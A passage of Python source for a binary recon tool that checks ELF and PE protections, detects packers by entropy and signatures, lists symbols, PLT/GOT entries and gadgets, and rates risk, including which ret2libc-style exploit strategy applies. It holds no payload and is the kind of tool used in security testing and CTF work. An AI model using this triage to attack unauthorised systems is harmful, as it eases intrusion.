    try:
        from pwn import ELF, context
    except ImportError as exc:
        msg = "pwntools is not installed. Install with: pip install pwntools"
        print(f"{C.RED}[!] {msg}{C.RESET}")
        raise MissingDependencyError(msg) from exc

    context.log_level = "error"

    try:
        elf = ELF(path, checksec=False)
    except Exception as e:
        msg = f"Failed to load binary as ELF: {e}"
        print(f"{C.RED}[!] {msg}{C.RESET}")
        raise MalformedBinaryError(msg) from e

    banner("PROTECTIONS (checksec)")

    nx_color = C.GREEN if elf.nx else C.RED
    kv("NX", "Enabled" if elf.nx else "Disabled", nx_color)
    note("Stack is non-executable, need ROP/ret2libc instead of direct shellcode" if elf.nx
         else "Stack is executable, shellcode can be placed and run directly")

    pie_color = C.GREEN if elf.pie else C.RED
    kv("PIE", "Enabled" if elf.pie else "Disabled", pie_color)
    note("Addresses are randomized each run, need an info-leak before any jump" if elf.pie
         else "Addresses are fixed (static base), can target addresses directly without a leak")
    if elf.pie:
        kv("PIE Base", f"0x{elf.address:x}", C.CYAN)
        note("Static/default base as loaded from disk (0x0 unless mapped) — real runtime base needs a leak")

    canary_color = C.GREEN if elf.canary else C.RED
    kv("Canary", "Enabled" if elf.canary else "Disabled", canary_color)
    note("A guard value sits before the return address, need a leak or bypass" if elf.canary
         else "No protection on the return address, a classic buffer overflow may work directly")

    relro_val = elf.relro if elf.relro else "None"
    if elf.relro == "Full":
        relro_color = C.GREEN
        relro_note = "GOT is fully read-only after linking, GOT overwrite is not possible"
    elif elf.relro == "Partial":
        relro_color = C.YELLOW
        relro_note = "Part of the GOT is writable, check which entries are still open"
    else:
        relro_color = C.RED
        relro_note = "GOT is fully writable, GOT overwrite is a direct exploitation path"
    kv("RELRO", str(relro_val), relro_color)
    note(relro_note)

    stripped_color = C.YELLOW if elf.stripped else C.RESET
    kv("Stripped", "Yes" if elf.stripped else "No", stripped_color)
    note("No function names available, you'll rely on addresses and patterns only" if elf.stripped
         else "Function names are available, analysis is much easier")

    summary["format"] = "ELF"
    summary["nx"] = bool(elf.nx)
    summary["pie"] = bool(elf.pie)
    summary["canary"] = bool(elf.canary)
    summary["relro"] = str(relro_val)
    summary["stripped"] = bool(elf.stripped)

    try:
        fortify_color = C.GREEN if elf.fortify else C.RED
        kv("Fortify", "Enabled" if elf.fortify else "Disabled", fortify_color)
    except AttributeError:
        pass

    kv("Arch", f"{elf.arch} ({elf.bits}-bit, {elf.endian})", C.BLUE)

    if "build" in sections:
        show_build_info_elf(path, elf)

    section_entropies = {}
    overall_entropy = None
    has_sections = True
    if "packer" in sections or "entropy" in sections:
        num_sections = 0
        for sec in elf.iter_sections():
            num_sections += 1
            if sec.name and sec.header.sh_size:
                try:
                    data = sec.data()
                except Exception:
                    continue
                if data:
                    section_entropies[sec.name] = shannon_entropy(data)
        has_sections = num_sections > 0
        with open(path, "rb") as f:
            overall_entropy = shannon_entropy(f.read())

    if "packer" in sections:
        diec_result = run_diec(path)
        show_diec_result(diec_result)
        capa_results = run_capa(path)
        show_capa(capa_results)
        if capa_results is not None:
            summary["capa_count"] = len(capa_results)

        findings = detect_packer(list(section_entropies.keys()), section_entropies, is_pe=False,
                                  overall_entropy=overall_entropy, has_sections=has_sections)

        signals = []
        for raw_name in section_entropies.keys():
            key = raw_name.strip("\x00").strip().upper()
            if key in KNOWN_PACKER_SECTIONS:
                signals.append((35, f"section name matches {KNOWN_PACKER_SECTIONS[key]}",
                                 KNOWN_PACKER_SECTIONS[key]))
        if section_entropies:
            _, max_val = max(section_entropies.items(), key=lambda x: x[1])
            if max_val >= 7.5:
                signals.append((10, "high-entropy section", None))
        if has_sections:
            ratio = nonstandard_section_ratio(section_entropies.keys())
            if ratio >= 0.3:
                findings.append(("LOW", f"{ratio:.0%} of section names are non-standard/unrecognized"))
                signals.append((10, "unusual section-name ratio", None))
        elif overall_entropy is not None and overall_entropy >= 7.0:
            signals.append((20, "no section headers + high overall entropy", None))

        verdict = build_verdict(diec_result, signals, kind="Packer/Protector")
        show_packer(findings, summary=summary, verdict=verdict, diec_result=diec_result)

    if "entropy" in sections:
        show_entropy(overall_entropy, section_entropies, args, summary=summary)
        if overall_entropy is not None and overall_entropy >= 7.2:
            with open(path, "rb") as f:
                file_bytes = f.read()
            chi = chi_square_stat(file_bytes)
            rclass = randomness_class(overall_entropy, chi)
            note(f"Chi-square randomness read: {rclass} (chi²={chi:.1f}, "
                 f"expected ~255 for true randomness)")

    funcs = elf.functions

    if "functions" in sections:
        banner("FUNCTIONS")
        if not funcs:
            print(f"  {C.YELLOW}No functions available (likely stripped){C.RESET}")
        else:
            rows = sorted(funcs.items(), key=lambda x: x[1].address)
            total = len(rows)
            shown = rows if args.all else rows[:args.limit]
            print(f"  {C.BOLD}{'Address':<20}{'Size':<10}{'Name'}{C.RESET}")
            print(f"  {C.GRAY}{'-' * 60}{C.RESET}")
            for name, f in shown:
                width = 8 if elf.bits == 32 else 16
                addr_str = f"0x{f.address:0{width}x}"
                styled = f"{C.BOLD}{C.CYAN}{addr_str}{C.RESET}"
                pad = 20 + len(C.BOLD) + len(C.CYAN) + len(C.RESET)
                print(f"  {styled:<{pad}}{C.BOLD}{f.size:<10}{name}{C.RESET}")
            if not args.all and total > args.limit:
                remaining_note(total - args.limit, args.limit)

    string_rows = None
    if "strings" in sections or "interesting" in sections:
        string_rows = extract_strings(path, min_len=args.min_len)

    if "strings" in sections:
        show_strings(string_rows, args)

    if "interesting" in sections:
        show_interesting_strings(string_rows, args, summary=summary)

    if "symbols" in sections:
        banner("SYMBOLS")
        syms = elf.symbols
        if not syms:
            print(f"  {C.YELLOW}No symbols found{C.RESET}")
        else:
            rows = sorted(syms.items(), key=lambda x: x[1])
            total = len(rows)
            shown = rows if args.all else rows[:args.limit]
            print(f"  {C.BOLD}{'Address':<20}{'Name'}{C.RESET}")
            print(f"  {C.GRAY}{'-' * 60}{C.RESET}")
            for name, addr in shown:
                addr_line(addr, name, bits=elf.bits, funcs=funcs)
            if not args.all and total > args.limit:
                remaining_note(total - args.limit, args.limit)

    if "dangerous" in sections:
        name_set = set(elf.plt.keys()) | set(elf.symbols.keys())
        show_dangerous_functions(name_set, args, summary=summary)

    if "exploit" in sections:
        show_exploit_helper(path, elf, args, summary=summary)

    if "gadgets" in sections:
        # M2: never call `elf.libc`/`elf.libs` (would execute a patched copy
        # of the target via pwntools). Static-only scan; libc section omitted.
        show_gadgets(elf, args, libc=None, summary=summary)

    if "plt" in sections:
        banner("PLT (Procedure Linkage Table)")
        plt = elf.plt
        if plt:
            rows = sorted(plt.items(), key=lambda x: x[1])
            total = len(rows)
            shown = rows if args.all else rows[:args.limit]
            print(f"  {C.BOLD}{'Address':<20}{'Name'}{C.RESET}")
            print(f"  {C.GRAY}{'-' * 60}{C.RESET}")
            for name, addr in shown:
                addr_line(addr, name, bits=elf.bits, funcs=funcs)
            if not args.all and total > args.limit:
                remaining_note(total - args.limit, args.limit)
        else:
            print(f"  {C.YELLOW}No PLT entries (likely a static binary){C.RESET}")

    if "got" in sections:
        banner("GOT (Global Offset Table)")
        got = elf.got
        if got:
            rows = sorted(got.items(), key=lambda x: x[1])
            total = len(rows)
            shown = rows if args.all else rows[:args.limit]
            print(f"  {C.BOLD}{'Address':<20}{'Name'}{C.RESET}")
            print(f"  {C.GRAY}{'-' * 60}{C.RESET}")
            for name, addr in shown:
                addr_line(addr, name, color=C.MAGENTA, bits=elf.bits, funcs=funcs)
            if not args.all and total > args.limit:
                remaining_note(total - args.limit, args.limit)
        else:
            print(f"  {C.YELLOW}No GOT entries{C.RESET}")


# ───────────────────────────── PE ─────────────────────────────

def analyze_pe(path, sections, args, summary):
    try:
        import pefile
    except ImportError as exc:
        msg = "pefile is not installed. Install with: pip install pefile"
        print(f"{C.RED}[!] {msg}{C.RESET}")
        raise MissingDependencyError(msg) from exc

    try:
        pe = pefile.PE(path)
    except Exception as e:
        msg = f"Failed to load binary as PE: {e}"
        print(f"{C.RED}[!] {msg}{C.RESET}")
        raise MalformedBinaryError(msg) from e

    banner("PROTECTIONS (PE)")

    dll_char = pe.OPTIONAL_HEADER.DllCharacteristics
    is_64 = pe.OPTIONAL_HEADER.Magic == 0x20B

    aslr = bool(dll_char & 0x0040)          # DYNAMIC_BASE
    dep = bool(dll_char & 0x0100)           # NX_COMPAT
    high_entropy = bool(dll_char & 0x0020)  # HIGH_ENTROPY_VA
    no_seh = bool(dll_char & 0x0400)        # NO_SEH
    cfg = bool(dll_char & 0x4000)           # GUARD_CF

    aslr_color = C.RESET if aslr else C.RED
    kv("ASLR (Dynamic Base)", "Enabled" if aslr else "Disabled", aslr_color, key_width=26)
    note("Addresses are randomized each run, need an info-leak before any jump" if aslr
         else "Addresses are fixed, direct targeting is possible without a leak")

    dep_color = C.RESET if dep else C.RED
    kv("DEP/NX", "Enabled" if dep else "Disabled", dep_color, key_width=26)
    note("Stack/heap are non-executable, need ROP instead of direct shellcode" if dep
         else "Shellcode can be executed directly in writable memory")

    if is_64:
        he_color = C.RESET if high_entropy else C.RED
        kv("High-Entropy ASLR", "Enabled" if high_entropy else "Disabled", he_color, key_width=26)
        note("Full 64-bit address randomization, much larger brute-force space" if high_entropy
             else "Weaker ASLR randomization even though ASLR is on")

    cfg_color = C.RESET if cfg else C.RED
    kv("CFG (Control Flow Guard)", "Enabled" if cfg else "Disabled", cfg_color, key_width=26)
    note("Validates every indirect call target, makes ROP/JOP harder" if cfg
         else "No validation on indirect calls, an easier exploitation path")

    kv("SEH Usage", "Not Used" if no_seh else "Uses SEH", C.BLUE, key_width=26)
    if not no_seh:
        note("Program uses SEH — verify SafeSEH/SEHOP with a tool like mona.py before attempting SEH overwrite")

    kv("Machine", "x64" if is_64 else "x86", C.BLUE, key_width=26)
    kv("Entry Point", f"0x{pe.OPTIONAL_HEADER.AddressOfEntryPoint + pe.OPTIONAL_HEADER.ImageBase:x}", C.BLUE, key_width=26)
    kv("Image Base", f"0x{pe.OPTIONAL_HEADER.ImageBase:x}", C.BLUE, key_width=26)

    summary["format"] = "PE"
    summary["aslr"] = aslr
    summary["dep"] = dep
    summary["cfg"] = cfg

    if "build" in sections:
        show_build_info_pe(pe)

    section_entropies = {}
    overall_entropy = None
    import_count = 0
    imported_names = set()
    if hasattr(pe, "DIRECTORY_ENTRY_IMPORT"):
        for entry in pe.DIRECTORY_ENTRY_IMPORT:
            for imp in entry.imports:
                import_count += 1
                if imp.name:
                    imported_names.add(imp.name.decode(errors="ignore"))

    diec_result = None
    if "packer" in sections or "entropy" in sections:
        for sec in pe.sections:
            name = sec.Name.decode(errors="ignore").strip("\x00")
            try:
                data = sec.get_data()
                section_entropies[name] = shannon_entropy(data)
            except Exception:
                pass
        with open(path, "rb") as f:
            overall_entropy = shannon_entropy(f.read())

    is_dotnet = None
    if "packer" in sections:
        diec_result = run_diec(path)
        show_diec_result(diec_result)
        capa_results = run_capa(path)
        show_capa(capa_results)
        if capa_results is not None:
            summary["capa_count"] = len(capa_results)

        is_dotnet = pe_is_dotnet(pe, diec_result, path=path)

        raw_names = [sec.Name.decode(errors="ignore") for sec in pe.sections]
        base_findings = detect_packer(raw_names, section_entropies, is_pe=True,
                                       import_count=None if is_dotnet else import_count)

        # --- extra signals feeding the consolidated verdict ---
        signals = []

        for raw_name in raw_names:
            key = raw_name.strip("\x00").strip().upper()
            if key in KNOWN_PACKER_SECTIONS:
                signals.append((35, f"section name matches {KNOWN_PACKER_SECTIONS[key]}",
                                 KNOWN_PACKER_SECTIONS[key]))

        ep_bytes = pe_entry_point_bytes(pe)
        ep_match = match_entry_point_signature(ep_bytes)
        if ep_match:
            base_findings.append(("HIGH", f"Entry-point byte signature matches known stub: {ep_match} "
                                           f"(heuristic — non-exhaustive, verify with diec/PEiD/ropper)"))
            signals.append((35, f"entry-point signature: {ep_match}", ep_match))

        rwx_sections = []
        for sec in pe.sections:
            r, w, x = pe_section_perms(sec)
            sname = sec.Name.decode(errors="ignore").strip("\x00")
            if w and x:
                ent = section_entropies.get(sname, 0.0)
                rwx_sections.append((sname, ent))
        for sname, ent in rwx_sections:
            sev = "HIGH" if ent >= 7.0 else "MEDIUM"
            base_findings.append((sev, f"Section '{sname}' is RWX (writable + executable) with entropy "
                                       f"{ent:.2f}/8.0 — classic self-decrypting unpacker-stub signature"))
            if ent >= 7.0:
                signals.append((15, "RWX section at high entropy", None))

        packer_notes = []
        if not is_dotnet and imported_names and imported_names.issubset(UNPACKER_STUB_IMPORTS) \
                and len(imported_names & UNPACKER_STUB_IMPORTS) >= 2:
            base_findings.append(("HIGH", f"Entire import table ({', '.join(sorted(imported_names))}) is a "
                                           f"subset of the classic runtime-unpacker-stub import set"))
            signals.append((15, "unpacker-stub import shape", None))
        elif is_dotnet:
            packer_notes.append("Skipping low-import-count packer heuristic — this is a .NET/CLR binary "
                                 "(normal CLR exes import only _CorExeMain)")

        ratio = nonstandard_section_ratio(raw_names)
        if ratio >= 0.3:
            base_findings.append(("LOW", f"{ratio:.0%} of section names are non-standard/unrecognized — "
                                          f"consistent with a protector that randomizes section names"))
            signals.append((10, "unusual section-name ratio", None))

        overlay_size, cert_present = pe_overlay_info(path, pe)
        if overlay_size > 4096:
            base_findings.append(("MEDIUM", f"{overlay_size:,} bytes of overlay data after the last section "
                                             f"(and after any Authenticode certificate) — common in "
                                             f"self-extracting droppers"))
            signals.append((10, "large overlay", None))
        summary["overlay_size"] = overlay_size
        summary["has_signature"] = cert_present

        tls_count = pe_tls_callback_count(pe)
        if tls_count:
            base_findings.append(("MEDIUM", f"{tls_count} TLS callback(s) registered — code here runs "
                                             f"before the real entry point, a common anti-debug spot"))
            signals.append((10, "TLS callbacks present", None))
        summary["tls_callbacks"] = tls_count

        resource_hits, has_version = pe_resource_scan(pe)
        for type_name, ent, size in resource_hits[:10]:
            base_findings.append(("MEDIUM", f"Resource '{type_name}' ({size:,} bytes) has entropy "
                                             f"{ent:.2f}/8.0 — unusual for this resource type "
                                             f"(icons/bitmaps aside)"))
        if resource_hits:
            signals.append((10, "suspicious high-entropy resource(s)", None))
        if not has_version:
            base_findings.append(("LOW", "No VERSIONINFO resource present — legitimate signed software "
                                          "usually carries one"))
        summary["has_versioninfo"] = has_version

        if not cert_present:
            note_sev = "LOW" if not signals else "MEDIUM"
            base_findings.append((note_sev, "No Authenticode signature present (presence only — not "
                                             "validated/verified)"))

        verdict = build_verdict(diec_result, signals, kind="Packer/Protector")

        # possible multi-layer packing: an EP signature fired, but a *different*
        # section also independently looks packed
        if ep_match:
            other_hot = [n for n, e in rwx_sections if e >= 7.0] + \
                        [n for n, e in section_entropies.items() if e >= 7.5]
            other_hot = [n for n in set(other_hot)]
            if other_hot:
                packer_notes.append(f"Possible multi-layer protection — {ep_match} stub detected at the "
                                     f"entry point, plus independently high-entropy section(s): "
                                     f"{', '.join(other_hot[:3])}")

        show_packer(base_findings, summary=summary, verdict=verdict, diec_result=diec_result,
                    notes=packer_notes)
        summary["is_dotnet"] = is_dotnet

    if "entropy" in sections:
        show_entropy(overall_entropy, section_entropies, args, summary=summary)
        if overall_entropy is not None and overall_entropy >= 7.2:
            with open(path, "rb") as f:
                file_bytes = f.read()
            max_block, block_off = sliding_window_entropy(file_bytes)
            chi = chi_square_stat(file_bytes)
            rclass = randomness_class(overall_entropy, chi)
            note(f"Chi-square randomness read: {rclass} (chi²={chi:.1f}, "
                 f"expected ~255 for true randomness)")

    if "sections" in sections:
        banner("SECTIONS")
        rows = list(pe.sections)
        total = len(rows)
        shown = rows if args.all else rows[:args.limit]
        print(f"  {C.BOLD}{'Name':<12}{'VirtAddr':<14}{'VirtSize':<12}{'Perms'}{C.RESET}")
        print(f"  {C.GRAY}{'-' * 55}{C.RESET}")
        for sec in shown:
            name = sec.Name.decode(errors="ignore").strip("\x00")
            vaddr = sec.VirtualAddress + pe.OPTIONAL_HEADER.ImageBase
            vsize = sec.Misc_VirtualSize
            r = "R" if sec.IMAGE_SCN_MEM_READ else "-"
            w = "W" if sec.IMAGE_SCN_MEM_WRITE else "-"
            x = "X" if sec.IMAGE_SCN_MEM_EXECUTE else "-"
            perms = r + w + x
            perm_color = C.RED if (w == "W" and x == "X") else (C.YELLOW if x == "X" else C.RESET)
            print(f"  {name:<12}0x{vaddr:<12x}{vsize:<12}{perm_color}{perms}{C.RESET}")
        if not args.all and total > args.limit:
            remaining_note(total - args.limit, args.limit)

    string_rows = None
    if "strings" in sections or "interesting" in sections:
        string_rows = extract_strings(path, min_len=args.min_len)

    if "strings" in sections:
        show_strings(string_rows, args)

    if "interesting" in sections:
        show_interesting_strings(string_rows, args, summary=summary)

    if "imports" in sections:
        banner("IMPORTS (IAT) — by DLL")
        if hasattr(pe, "DIRECTORY_ENTRY_IMPORT"):
            for entry in pe.DIRECTORY_ENTRY_IMPORT:
                dll_name = entry.dll.decode(errors="ignore")
                print(f"\n  {C.BOLD}{C.BLUE}[{dll_name}]{C.RESET}")
                rows = list(entry.imports)
                total = len(rows)
                shown = rows if args.all else rows[:args.limit]
                for imp in shown:
                    name = imp.name.decode(errors="ignore") if imp.name else f"Ordinal_{imp.ordinal}"
                    if imp.address:
                        addr_line(imp.address, name, bits=64 if is_64 else 32)
                if not args.all and total > args.limit:
                    remaining_note(total - args.limit, args.limit)
        else:
            print(f"  {C.YELLOW}No imports found{C.RESET}")

    if "dangerous" in sections:
        name_set = set()
        if hasattr(pe, "DIRECTORY_ENTRY_IMPORT"):
            for entry in pe.DIRECTORY_ENTRY_IMPORT:
                for imp in entry.imports:
                    if imp.name:
                        name_set.add(imp.name.decode(errors="ignore"))
        show_dangerous_functions(name_set, args, summary=summary)

    if "exploit" in sections:
        banner("EXPLOIT HELPER (ret2libc / ret2system)")
        print(f"  {C.YELLOW}ret2system/ret2libc chains are a Linux ELF concept and don't apply "
              f"to PE binaries — for Windows this would be a ROP/shellcode chain instead{C.RESET}")

    if "gadgets" in sections:
        banner("ROP GADGETS")
        print(f"  {C.YELLOW}The byte-pattern gadget search here targets x86/x64 System V calling "
              f"convention gadgets; for Windows ROP chains use a dedicated tool like ropper "
              f"against this PE{C.RESET}")

    if "exports" in sections:
        banner("EXPORTS")
        if hasattr(pe, "DIRECTORY_ENTRY_EXPORT"):
            base = pe.OPTIONAL_HEADER.ImageBase
            rows = list(pe.DIRECTORY_ENTRY_EXPORT.symbols)
            total = len(rows)
            shown = rows if args.all else rows[:args.limit]
            for exp in shown:
                name = exp.name.decode(errors="ignore") if exp.name else f"Ordinal_{exp.ordinal}"
                addr_line(base + exp.address, name, color=C.MAGENTA, bits=64 if is_64 else 32)
            if not args.all and total > args.limit:
                remaining_note(total - args.limit, args.limit)
        else:
            print(f"  {C.YELLOW}No exports (normal for a regular EXE, expected for a DLL){C.RESET}")


# ───────────────────────────── MAIN ─────────────────────────────

def compute_risk_verdict(summary):
    """Shared scoring logic used by both the text RISK SUMMARY and --json
    output, so the two never drift out of sync."""
    fmt = summary.get("format", "?")
    score = 0

    if fmt == "ELF":
        if not summary.get("nx"):
            score += 2
        if not summary.get("pie"):
            score += 1
        if not summary.get("canary"):
            score += 2
        relro = summary.get("relro")
        if relro is not None and relro != "Full":
            score += 1
    elif fmt == "PE":
        if not summary.get("aslr"):
            score += 1
        if not summary.get("dep"):
            score += 2
        if not summary.get("cfg"):
            score += 1

    if "entropy" in summary and summary["entropy"] >= 7.2:
        score += 1

    band = summary.get("packer_band")
    if band == "HIGH":
        score += 3
    elif band == "MEDIUM":
        score += 2
    elif band == "LOW":
        score += 1
    elif summary.get("packer_findings"):  # fallback if verdict wasn't computed
        score += 2

    if summary.get("overlay_size", 0) > 4096:
        score += 1
    if summary.get("tls_callbacks", 0) > 0:
        score += 1
    if summary.get("has_signature") is False and band in ("HIGH", "MEDIUM"):
        score += 1
    if summary.get("capa_count", 0) > 0:
        score += 1

    if "dangerous_count" in summary:
        sev_points = {"CRITICAL": 3, "HIGH": 2, "MEDIUM": 1, "LOW": 0}
        score += sev_points.get(summary.get("dangerous_top"), 0)
    if summary.get("interesting_count"):
        score += 1
    strat = summary.get("exploit_strategy")
    if strat == "A":
        score += 2
    elif strat in ("B", "C", "D"):
        score += 1

    if score <= 2:
        verdict = "LOW"
    elif score <= 5:
        verdict = "MEDIUM"
    else:
        verdict = "HIGH"
    return score, verdict


def build_json_report(path, summary):
    """A clean, machine-readable dict for --json — meant to be piped
    straight into a pentest-report generator or another tool."""
    score, verdict = compute_risk_verdict(summary)
    exploit_labels = {
        "A": "ret2system (direct, no leak)",
        "B": "ret2libc (leak needed)",
        "C": "execve syscall chain (no libc needed)",
        "D": "open/read/write flag chain (no libc needed)",
        None: None,
    }
    report = {
        "file": os.path.abspath(path),
        "format": summary.get("format"),
        "protections": {},
        "risk": {
            "score": score,
            "verdict": verdict,
        },
    }

    if summary.get("format") == "ELF":
        report["protections"] = {
            "nx": summary.get("nx"),
            "pie": summary.get("pie"),
            "canary": summary.get("canary"),
            "relro": summary.get("relro"),
            "stripped": summary.get("stripped"),
        }
    elif summary.get("format") == "PE":
        report["protections"] = {
            "aslr": summary.get("aslr"),
            "dep": summary.get("dep"),
            "cfg": summary.get("cfg"),
        }
        report["dotnet"] = summary.get("is_dotnet")
        report["overlay_size"] = summary.get("overlay_size")
        report["has_signature"] = summary.get("has_signature")
        report["tls_callbacks"] = summary.get("tls_callbacks")
        report["has_versioninfo"] = summary.get("has_versioninfo")

    if "entropy" in summary:
        report["entropy"] = summary["entropy"]
    if "packer_findings" in summary:
        report["packer_findings"] = summary["packer_findings"]
    if "capa_count" in summary:
        report["capa_capability_count"] = summary["capa_count"]
    if "packer_name" in summary:
        report["packer_verdict"] = {
            "name": summary.get("packer_name"),
            "confidence": summary.get("packer_confidence"),
            "band": summary.get("packer_band"),
        }
    if "dangerous_count" in summary:
        report["dangerous_functions"] = {
            "count": summary["dangerous_count"],
            "highest_severity": summary.get("dangerous_top"),
        }
    if "interesting_count" in summary:
        report["interesting_strings"] = summary["interesting_count"]
    if "gadgets_found" in summary:
        report["gadgets_found"] = summary["gadgets_found"]
    if "exploit_strategy" in summary:
        strat = summary["exploit_strategy"]
        report["exploit"] = {
            "strategy": strat,
            "description": exploit_labels.get(strat),
        }

    return report


def show_summary(summary):
    banner("RISK SUMMARY")

    fmt = summary.get("format", "?")
    print(f"  {C.BOLD}{C.GRAY}{'Format':<18}{C.RESET}{C.BOLD}{C.BLUE}{fmt}{C.RESET}")

    if fmt == "ELF":
        checks = [
            ("NX", summary.get("nx"), 2),
            ("PIE", summary.get("pie"), 1),
            ("Canary", summary.get("canary"), 2),
        ]
        for label, enabled, penalty in checks:
            mark = f"{C.GREEN}✓ Enabled{C.RESET}" if enabled else f"{C.RED}✗ Disabled{C.RESET}"
            print(f"  {C.BOLD}{C.GRAY}{label:<18}{C.RESET}{mark}")
        relro = summary.get("relro")
        if relro is not None:
            relro_color = C.GREEN if relro == "Full" else (C.YELLOW if relro == "Partial" else C.RED)
            print(f"  {C.BOLD}{C.GRAY}{'RELRO':<18}{C.RESET}{relro_color}{relro}{C.RESET}")
        if summary.get("stripped"):
            print(f"  {C.BOLD}{C.GRAY}{'Stripped':<18}{C.RESET}{C.YELLOW}Yes{C.RESET}")

    elif fmt == "PE":
        checks = [
            ("ASLR", summary.get("aslr"), 1),
            ("DEP/NX", summary.get("dep"), 2),
            ("CFG", summary.get("cfg"), 1),
        ]
        for label, enabled, penalty in checks:
            mark = f"{C.GREEN}✓ Enabled{C.RESET}" if enabled else f"{C.RED}✗ Disabled{C.RESET}"
            print(f"  {C.BOLD}{C.GRAY}{label:<18}{C.RESET}{mark}")
        if summary.get("is_dotnet") is not None:
            print(f"  {C.BOLD}{C.GRAY}{'.NET/CLR':<18}{C.RESET}"
                  f"{C.CYAN if summary['is_dotnet'] else C.RESET}"
                  f"{'Yes' if summary['is_dotnet'] else 'No'}{C.RESET}")

    if "entropy" in summary:
        overall = summary["entropy"]
        print(f"  {C.BOLD}{C.GRAY}{'Entropy':<18}{C.RESET}{entropy_bar(overall, width=16)} "
              f"{overall:.2f}/8.00")

    if "packer_name" in summary:
        name = summary.get("packer_name")
        band = summary.get("packer_band", "NONE")
        color = {"HIGH": C.RED, "MEDIUM": C.YELLOW, "LOW": C.RESET, "NONE": C.GREEN}.get(band, C.RESET)
        label = f"{name} ({summary.get('packer_confidence', 0)}%)" if name else "None detected"
        print(f"  {C.BOLD}{C.GRAY}{'Packer/Protector':<18}{C.RESET}{color}{label}{C.RESET}")
    elif "packer_findings" in summary:
        count = summary["packer_findings"]
        color = C.RED if count else C.GREEN
        print(f"  {C.BOLD}{C.GRAY}{'Packer signals':<18}{C.RESET}{color}{count} finding(s){C.RESET}")

    if summary.get("overlay_size", 0) > 4096:
        print(f"  {C.BOLD}{C.GRAY}{'Overlay':<18}{C.RESET}{C.YELLOW}{summary['overlay_size']:,} bytes{C.RESET}")
    if "has_signature" in summary:
        sig = summary["has_signature"]
        print(f"  {C.BOLD}{C.GRAY}{'Digital Signature':<18}{C.RESET}"
              f"{C.GREEN if sig else C.YELLOW}{'Present' if sig else 'Absent'}{C.RESET}")
    if summary.get("tls_callbacks", 0) > 0:
        print(f"  {C.BOLD}{C.GRAY}{'TLS Callbacks':<18}{C.RESET}{C.YELLOW}{summary['tls_callbacks']}{C.RESET}")
    if "capa_count" in summary:
        count = summary["capa_count"]
        color = C.RED if count else C.GREEN
        print(f"  {C.BOLD}{C.GRAY}{'Capa matches':<18}{C.RESET}{color}{count} capability(ies){C.RESET}")

    if "dangerous_count" in summary:
        count = summary["dangerous_count"]
        top = summary.get("dangerous_top")
        color = C.GREEN if count == 0 else C.RED
        extra = f"  (highest: {badge(top)})" if top else ""
        print(f"  {C.BOLD}{C.GRAY}{'Dangerous funcs':<18}{C.RESET}{color}{count} found{C.RESET}{extra}")

    if "interesting_count" in summary:
        count = summary["interesting_count"]
        color = C.YELLOW if count else C.GREEN
        print(f"  {C.BOLD}{C.GRAY}{'Interesting hits':<18}{C.RESET}{color}{count} flagged{C.RESET}")

    if "exploit_strategy" in summary:
        strat = summary["exploit_strategy"]
        label = {"A": "ret2system (direct, no leak)", "B": "ret2libc (leak needed)",
                  "C": "execve syscall chain", "D": "open/read/write flag chain",
                  None: "none found"}.get(strat, "none found")
        color = C.RED if strat == "A" else (C.YELLOW if strat in ("B", "C", "D") else C.GREEN)
        print(f"  {C.BOLD}{C.GRAY}{'Exploit path':<18}{C.RESET}{color}{label}{C.RESET}")

    score, verdict = compute_risk_verdict(summary)
    vcolor = {"LOW": C.GREEN, "MEDIUM": C.YELLOW, "HIGH": C.RED}[verdict]

    print(f"\n  {C.BOLD}{C.GRAY}{'Overall verdict':<18}{C.RESET}{C.BOLD}{vcolor}[ {verdict} RISK ]{C.RESET}")
    note("Score only reflects the sections you actually ran — add --section entropy packer "
         "dangerous interesting for a fuller picture")


def _positive_int(min_value=0):
    def validator(value):
        try:
            ivalue = int(value)
        except ValueError:
            raise argparse.ArgumentTypeError(f"{value!r} is not an integer")
        if ivalue < min_value:
            raise argparse.ArgumentTypeError(f"must be >= {min_value}, got {ivalue}")
        return ivalue
    return validator


def parse_args():
    parser = argparse.ArgumentParser(
        prog="battar",
        description="Quick static recon for ELF & PE (exe) binaries"
    )
    parser.add_argument("binary", help="Path to the binary to analyze")
    parser.add_argument(
        "--section", "--sections", dest="section", nargs="+", metavar="NAME",
        choices=ALL_SECTIONS,
        help=f"Only show these listing sections. Choices: {', '.join(ALL_SECTIONS)}. "
             f"(file info & protections always print)"
    )
    parser.add_argument(
        "--all", action="store_true",
        help="Show every entry in listing sections (no truncation)"
    )
    parser.add_argument(
        "--limit", type=_positive_int(0), default=DEFAULT_LIMIT, metavar="N",
        help=f"Max rows to show per listing section before truncating (default: {DEFAULT_LIMIT})"
    )
    parser.add_argument(
        "--min-len", type=_positive_int(1), default=4, metavar="N",
        help="Minimum length for the strings section (default: 4)"
    )
    parser.add_argument(
        "--auto-offset", action="store_true",
        help="DYNAMIC: actually run the target locally with a cyclic pattern to auto-detect the "
             "overflow OFFSET for --section exploit. Off by default. NOT sufficient on its own: "
             "requires explicit authorization via " + DYNAMIC_EXECUTION_FLAG + ", TTY confirmation, "
             "and a verified safe environment, else refused."
    )
    parser.add_argument(
        "--auto-offset-timeout", type=_positive_int(1), default=5, metavar="SECONDS",
        help="How long to wait for the target to crash during --auto-offset (default: 5)"
    )
    parser.add_argument(
        DYNAMIC_EXECUTION_FLAG, dest="allow_target_execution", action="store_true",
        help="DYNAMIC SAFETY: explicitly authorize BattaR to execute the analyzed target "
             "locally for authorized dynamic analysis (e.g. --auto-offset). Requires a TTY "
             "confirmation interactively, a verified safe environment, and is REFUSED if those "
             "cannot be established. Without this flag, static analysis never executes the target."
    )
    parser.add_argument(
        "--json", action="store_true",
        help="Print the risk summary as a single JSON object instead of colored terminal "
             "output — for piping into a report generator or another tool"
    )
    return parser.parse_args()


def main():
    args = parse_args()

    if not args.json:
        intro_banner()

    path = args.binary
    if not os.path.isfile(path):
        if args.json:
            print(json.dumps({"error": f"file not found: {path}",
                              "error_type": "missing_file", "error_code": "MISSING_FILE"}, indent=2))
        else:
            print(f"{C.RED}[!] File not found: {path}{C.RESET}")
        sys.exit(1)
    # readability
    try:
        with open(path, "rb"):
            pass
    except PermissionError as exc:
        if args.json:
            print(json.dumps({"error": f"permission denied reading {path}: {exc}",
                              "error_type": "permission_denied", "error_code": "PERMISSION_DENIED"}, indent=2))
        else:
            print(f"{C.RED}[!] Permission denied reading {path}: {exc}{C.RESET}")
        sys.exit(1)
    except OSError as exc:
        if args.json:
            print(json.dumps({"error": f"cannot read {path}: {exc}",
                              "error_type": "read_failed", "error_code": "READ_FAILED"}, indent=2))
        else:
            print(f"{C.RED}[!] Cannot read {path}: {exc}{C.RESET}")
